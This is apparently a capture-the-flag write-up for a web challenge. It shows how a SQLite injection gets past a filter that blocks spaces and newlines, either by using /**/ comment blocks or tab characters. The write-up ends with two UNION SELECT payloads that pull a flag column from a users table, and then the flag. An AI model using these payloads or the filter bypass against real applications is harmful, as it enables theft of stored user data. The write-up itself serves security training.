# WannaGame Freshman 2026 - SQLi Bypass WAF

### Category: Web

### Description:
>Author: vivixect0r

## Solution

The name tells us that this problem is about SQLi, and we can see the flag stored in `users` as `flag`

>    cur.execute("""
>
>        CREATE TABLE users (
>
>            id INTEGER PRIMARY KEY,
>
>            username TEXT,
>
>            password TEXT,
>
>            flag TEXT
>
>        )
>
>    """)

We can also see that the database here is SQLite

>import sqlite3

The blocked list include space, newline, carriage return, form feed, vertical tab

>BLOCKED_WS = [" ", "\n", "\r", "\f", "\v"]

So I searched for `sqlite bypass whitespace` and found that SQLite treats `/**/` as ignorable whitespace. The previous `SELECT` command included four elements, but the first `id` element is an `INTEGER`, so we can put our `flag` anywhere among the other three. And there we have our payload:

![payload1](./images/14.png)

After the contest, I found out that there was an easier solution, the blocked list didn't include horizontal tab `\t`, it is also a valid whitespace so we have our second payload:

![payload2](./images/15.png)

### Final payloads

a'/\*\*/union/\*\*/select/\*\*/null,null,null,flag/\*\*/from/\*\*/users;--/\*\*/-

a'	union	select	null,null,null,flag	from	users;--	-

### Flag
W1{i_miss_kaori}